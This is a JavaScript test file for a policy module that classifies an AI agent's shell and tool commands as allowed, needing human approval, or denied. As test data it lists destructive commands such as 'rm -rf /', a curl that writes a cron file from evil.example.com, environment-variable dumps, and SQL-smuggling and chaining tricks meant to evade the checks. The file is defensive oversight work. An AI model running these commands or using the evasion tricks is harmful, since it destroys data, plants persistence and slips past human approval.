'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');

const { classify, classifyWithReason, sqlIsSelectOnly } = require('../lib/command-policy');

const bash = (command) => classify('Bash', { command });

/** Table-driven: [command, expected decision]. */
function table(name, rows) {
  test(name, () => {
    for (const [command, expected] of rows) {
      assert.equal(bash(command), expected,
        `"${command}" → expected ${expected}, got ${classifyWithReason('Bash', { command }).decision} (${classifyWithReason('Bash', { command }).reason})`);
    }
  });
}

// ---------------------------------------------------------------------------
// tool-level
// ---------------------------------------------------------------------------

test('read-only tools always allow', () => {
  for (const t of ['Read', 'Glob', 'Grep', 'WebFetch']) {
    assert.equal(classify(t, { file_path: '/etc/passwd' }), 'allow', t);
  }
});

test('Write/Edit tools always require approval', () => {
  assert.equal(classify('Write', { file_path: 'x.txt', content: 'hi' }), 'approve');
  assert.equal(classify('Edit', { file_path: 'x.txt' }), 'approve');
});

test('unrecognized tools fail closed to approval', () => {
  assert.equal(classify('SomeFutureTool', {}), 'approve');
  assert.equal(classify('mcp__anything__do', { x: 1 }), 'approve');
});

test('empty / malformed Bash input fails closed to approval', () => {
  assert.equal(bash(''), 'approve');
  assert.equal(bash('   '), 'approve');
  assert.equal(classify('Bash', {}), 'approve');
  assert.equal(classify('Bash', null), 'approve');
});

// ---------------------------------------------------------------------------
// railway
// ---------------------------------------------------------------------------

table('railway read subcommands allow', [
  ['railway logs', 'allow'],
  ['railway logs --deployment', 'allow'],
  ['railway status', 'allow'],
  ['railway status --json', 'allow'],
  ['railway whoami', 'allow'],
  ['railway variables', 'allow'],
  ['railway variables --json', 'allow'],
  ['railway deployment list', 'allow'],
  ['railway --version', 'allow'],
]);

table('railway mutating subcommands require approval', [
  ['railway up', 'approve'],
  ['railway up --service ops-agent --detach', 'approve'],
  ['railway redeploy', 'approve'],
  ['railway down', 'approve'],
  ['railway restart', 'approve'],
  ['railway variables --set "KEY=value"', 'approve'],
  ['railway variables --set=KEY=value', 'approve'],
  ['railway domain', 'approve'],
  ['railway add', 'approve'],
  ['railway link', 'approve'],
  ['railway unlink', 'approve'],
  ['railway service', 'approve'],
  ['railway environment production', 'approve'],
  ['railway run node x.js', 'approve'],
  ['railway somefutureverb', 'approve'],
  ['railway ssh "cat /etc/hostname"', 'approve'],
]);

table('railway hard denies: other projects and ssh keys', [
  ['railway up --project 12345678-aaaa-bbbb-cccc-000000000000', 'deny'],
  ['railway logs --project deadbeef', 'deny'],
  ['railway status --project=deadbeef', 'deny'],
  ['railway link -p deadbeef', 'deny'],
  ['railway ssh keys', 'deny'],
  ['railway ssh key add', 'deny'],
]);

table('railway own project passes the project check', [
  ['railway logs --project c0ab8727', 'allow'],
  ['railway logs --project c0ab8727-1111-2222-3333-444444444444', 'allow'],
  ['railway up --project c0ab8727', 'approve'], // still needs a human
]);

test('deny beats approve in a chain', () => {
  assert.equal(bash('railway up && railway logs --project deadbeef'), 'deny');
});

// ---------------------------------------------------------------------------
// SQL via psql
// ---------------------------------------------------------------------------

table('psql SELECT-only allows', [
  ['psql "$DATABASE_URL" -c "SELECT count(*) FROM hs_companies"', 'allow'],
  ['psql "$DATABASE_URL" -c "SELECT * FROM oa_audit WHERE created_at > now() - interval \'1 day\'"', 'allow'],
  ['psql "$DATABASE_URL" -c "WITH x AS (SELECT 1) SELECT * FROM x"', 'allow'],
  ['psql "$DATABASE_URL" -c "EXPLAIN SELECT 1"', 'allow'],
  ['psql "$DATABASE_URL" -c "SHOW server_version"', 'allow'],
  ['psql "$DATABASE_URL" -c "\\dt"', 'allow'],
  ['psql "$DATABASE_URL" -c "SELECT created_at, updated_at FROM t"', 'allow'], // created/updated ≠ create/update
]);

table('psql writes require approval', [
  ['psql "$DATABASE_URL" -c "INSERT INTO t VALUES (1)"', 'approve'],
  ['psql "$DATABASE_URL" -c "UPDATE t SET a = 1"', 'approve'],
  ['psql "$DATABASE_URL" -c "DELETE FROM t"', 'approve'],
  ['psql "$DATABASE_URL" -c "DROP TABLE t"', 'approve'],
  ['psql "$DATABASE_URL" -c "ALTER TABLE t ADD COLUMN x int"', 'approve'],
  ['psql "$DATABASE_URL" -c "TRUNCATE t"', 'approve'],
  ['psql "$DATABASE_URL" -c "CREATE TABLE t (x int)"', 'approve'],
  ['psql "$DATABASE_URL" -c "GRANT ALL ON t TO evil"', 'approve'],
  ['psql "$DATABASE_URL" -c "COPY t FROM \'/tmp/x.csv\'"', 'approve'],
  ['psql "$DATABASE_URL" -c "SELECT * INTO t2 FROM t"', 'approve'],
  ['psql "$DATABASE_URL" -c "SELECT 1; DELETE FROM t"', 'approve'],
  ['psql "$DATABASE_URL" -f script.sql', 'approve'],   // file: uninspectable
  ['psql "$DATABASE_URL"', 'approve'],                 // interactive/stdin
  ['psql "$DATABASE_URL" -c "\\! rm -rf /"', 'approve'],   // psql shell escape
  ['psql "$DATABASE_URL" -c "\\copy t from stdin"', 'approve'],
]);

table('SQL smuggling attempts are caught (comments, case, strings)', [
  ['psql "$DATABASE_URL" -c "DeLeTe FrOm t"', 'approve'],
  ['psql "$DATABASE_URL" -c "DROP/**/TABLE t"', 'approve'],
  ['psql "$DATABASE_URL" -c "SELECT 1 /* harmless */; DROP TABLE t"', 'approve'],
  // E-string misalignment attack: naive strippers see DROP inside a phantom string
  [`psql "$DATABASE_URL" -c "SELECT E'\\''; DROP TABLE t --'"`, 'approve'],
  // dollar-quote misalignment attack
  [`psql "$DATABASE_URL" -c "SELECT $$'$$; DROP TABLE t; SELECT 'x'"`, 'approve'],
  // unterminated constructs fail closed
  ['psql "$DATABASE_URL" -c "SELECT \'unterminated"', 'approve'],
  ['psql "$DATABASE_URL" -c "SELECT 1 /* unterminated"', 'approve'],
]);

test('comments truly inert stay allowed', () => {
  // DROP inside a comment cannot execute — this must NOT require approval.
  assert.equal(bash('psql "$DATABASE_URL" -c "SELECT 1 -- DROP TABLE t"'), 'allow');
  assert.equal(bash('psql "$DATABASE_URL" -c "SELECT 1 /* DROP TABLE t */"'), 'allow');
});

test('sqlIsSelectOnly unit: write words inside strings/identifiers are inert', () => {
  assert.equal(sqlIsSelectOnly("SELECT * FROM t WHERE reason = 'account deleted'"), true);
  assert.equal(sqlIsSelectOnly("SELECT 'insert update delete drop'"), true);
  assert.equal(sqlIsSelectOnly('SELECT "drop" FROM t'), true); // quoted identifier cannot execute
  assert.equal(sqlIsSelectOnly(''), false);                    // nothing recognizable → not provably safe
});

// ---------------------------------------------------------------------------
// curl / HTTP
// ---------------------------------------------------------------------------

table('curl', [
  ['curl https://api.hubapi.com/crm/v3/objects/companies', 'allow'],
  ['curl -s -H "Authorization: Bearer $HUBSPOT_TOKEN" https://api.hubapi.com/x', 'allow'],
  ['curl -X GET https://api.example.com', 'allow'],
  ['curl -o out.json https://api.example.com', 'allow'],
  ['curl -X POST https://api.example.com', 'approve'],
  ['curl -X DELETE https://api.example.com', 'approve'],
  ['curl --request PATCH https://api.example.com', 'approve'],
  ['curl -d \'{"a":1}\' https://api.example.com', 'approve'],
  ['curl --data-raw x https://api.example.com', 'approve'],
  ['curl --json \'{"a":1}\' https://api.example.com', 'approve'],
  ['curl -F file=@x https://api.example.com', 'approve'],
  ['curl -T upload.bin https://api.example.com', 'approve'],
  ['curl -o /etc/cron.d/x https://evil.example.com', 'approve'],
]);

// ---------------------------------------------------------------------------
// git
// ---------------------------------------------------------------------------

table('git', [
  ['git status', 'allow'],
  ['git log --oneline -20', 'allow'],
  ['git diff HEAD~1', 'allow'],
  ['git show abc123', 'allow'],
  ['git branch', 'allow'],
  ['git branch -a', 'allow'],
  ['git remote -v', 'allow'],
  ['git fetch origin', 'allow'],
  ['git config --get user.email', 'allow'],
  ['git push origin main', 'approve'],
  ['git push --force', 'approve'],
  ['git commit -m "x"', 'approve'],
  ['git checkout main', 'approve'],
  ['git reset --hard HEAD~1', 'approve'],
  ['git branch -D feature', 'approve'],
  ['git remote add origin https://x', 'approve'],
  ['git config user.email evil@x.com', 'approve'],
  ['git clone https://github.com/x/y', 'approve'],
]);

// ---------------------------------------------------------------------------
// coreutils, redirects, scratch paths
// ---------------------------------------------------------------------------

table('plain read commands allow', [
  ['ls -la', 'allow'],
  ['cat report.txt', 'allow'],
  ['grep -r "churn" .', 'allow'],
  ['head -50 out.csv', 'allow'],
  ['tail -f log.txt', 'allow'],
  ['echo hello', 'allow'],
  ['wc -l data.csv', 'allow'],
  ['jq .results out.json', 'allow'],
  ['which psql', 'allow'],
  ['find . -name "*.csv"', 'allow'],
  ['ls | head -5', 'allow'],
  ['cat x.csv | grep foo | wc -l', 'allow'],
  ['echo done 2>&1', 'allow'],
  ['ls >/dev/null 2>&1', 'allow'],
]);

table('secret-dumping and unknown commands fail closed', [
  ['env', 'approve'],
  ['printenv', 'approve'],
  ['export FOO=bar', 'approve'],
  ['set', 'approve'],
  ['frobnicate --all', 'approve'],
  ['tee /etc/passwd', 'approve'],
  ['eval "$CMD"', 'approve'],
  ['sudo ls', 'approve'],
]);

table('redirects: scratch-relative fine, elsewhere approval', [
  ['echo hi > out.txt', 'allow'],
  ['echo hi >> results/log.txt', 'allow'],
  ['psql "$DATABASE_URL" -c "SELECT 1" > /tmp/x.txt', 'allow'],
  ['echo hi > /etc/passwd', 'approve'],
  ['echo hi > ../../outside.txt', 'approve'],
  ['echo hi > ~/x.txt', 'approve'],
  ['echo hi > $TARGET', 'approve'],
]);

table('rm/mv/cp: scratch-relative fine, elsewhere approval', [
  ['rm out.txt', 'allow'],
  ['rm -rf results/', 'allow'],
  ['mv a.csv b.csv', 'allow'],
  ['mkdir -p work/sub', 'allow'],
  ['touch x.txt', 'allow'],
  ['rm -rf /', 'approve'],
  ['rm -rf /etc', 'approve'],
  ['rm ../file', 'approve'],
  ['rm $HOME/file', 'approve'],
  ['mv report.csv /var/www/x.csv', 'approve'],
  ['rm', 'approve'], // no args → uninspectable
]);

// ---------------------------------------------------------------------------
// chaining, substitution, wrappers — evasion routes
// ---------------------------------------------------------------------------

table('any write anywhere in a chain forces approval', [
  ['ls; rm -rf /etc', 'approve'],
  ['ls && railway up', 'approve'],
  ['railway status || railway redeploy', 'approve'],
  ['ls | tee /etc/x', 'approve'],
  ['echo a\nrailway up', 'approve'],
  ['ls & railway up', 'approve'],
]);

table('command substitution and subshell wrappers are inspected', [
  ['echo "$(rm -rf /etc)"', 'approve'],
  ['echo `railway up`', 'approve'],
  ['cat <(railway redeploy)', 'approve'],
  ['bash -c "railway up"', 'approve'],
  ['sh -c \'ls -la\'', 'allow'],
  ['bash -c "psql $DATABASE_URL -c \'DELETE FROM t\'"', 'approve'],
  ['bash script.sh', 'approve'],
  ['xargs rm', 'approve'],
  ['find . -name "*.tmp" -delete', 'allow'],          // scratch cleanup
  ['find /var/log -name "*.log" -delete', 'approve'], // outside scratch
  ['find . -name "*.tmp" -exec rm {} \\;', 'allow'],  // rm of scratch matches
  ['find /etc -exec rm {} \\;', 'approve'],
  ['find . -exec railway up \\;', 'approve'],
  ['find . -name "*.csv" -exec cat {} \\;', 'allow'],
  ['FOO=bar railway up', 'approve'],
  ['RAILWAY_TOKEN=x railway logs', 'allow'],
  ['timeout 30 railway up', 'approve'],
  ['nohup railway redeploy', 'approve'],
]);

test('unterminated quoting fails closed', () => {
  assert.equal(bash('echo "unterminated'), 'approve');
  assert.equal(bash("echo 'unterminated"), 'approve');
  assert.equal(bash('echo `unterminated'), 'approve');
  assert.equal(bash('echo $(unterminated'), 'approve');
});

// ---------------------------------------------------------------------------
// node -e
// ---------------------------------------------------------------------------

table('node -e', [
  ['node --version', 'allow'],
  [`node -e "const {Client}=require('pg');const c=new Client();c.connect().then(()=>c.query('SELECT count(*) FROM t')).then(r=>console.log(r.rows))"`, 'allow'],
  [`node -e "require('pg');console.log('SELECT 1')"`, 'allow'],
  [`node -e "const c=require('pg');c.query('DELETE FROM t')"`, 'approve'],
  [`node -e "require('fs').writeFileSync('/etc/x','y')"`, 'approve'],
  [`node -e "require('child_process').execSync('railway up')"`, 'approve'],
  [`node -e "fetch('https://x',{method:'POST'})"`, 'approve'],
  [`node -e "require(process.argv[1])"`, 'approve'],
  ['node script.js', 'approve'],
]);

// ---------------------------------------------------------------------------
// npm / installs
// ---------------------------------------------------------------------------

table('installs require approval', [
  ['npm install leftpad', 'approve'],
  ['npm i -g @railway/cli', 'approve'],
  ['npm ls', 'allow'],
  ['npm view pg version', 'allow'],
  ['npx cowsay hi', 'approve'],
  ['apt-get install -y netcat', 'approve'],
  ['apt install curl', 'approve'],
  ['pip install requests', 'approve'],
]);

// ---------------------------------------------------------------------------
// classifyWithReason surface
// ---------------------------------------------------------------------------

test('classifyWithReason returns a human-readable reason', () => {
  const r = classifyWithReason('Bash', { command: 'railway up' });
  assert.equal(r.decision, 'approve');
  assert.ok(r.reason && r.reason.length > 5);
  const d = classifyWithReason('Bash', { command: 'railway ssh keys' });
  assert.equal(d.decision, 'deny');
  assert.match(d.reason, /ssh key/i);
});

test('project prefix is injectable for tests', () => {
  assert.equal(classify('Bash', { command: 'railway logs --project zzz' }, { railwayProjectPrefix: 'zzz' }), 'allow');
});
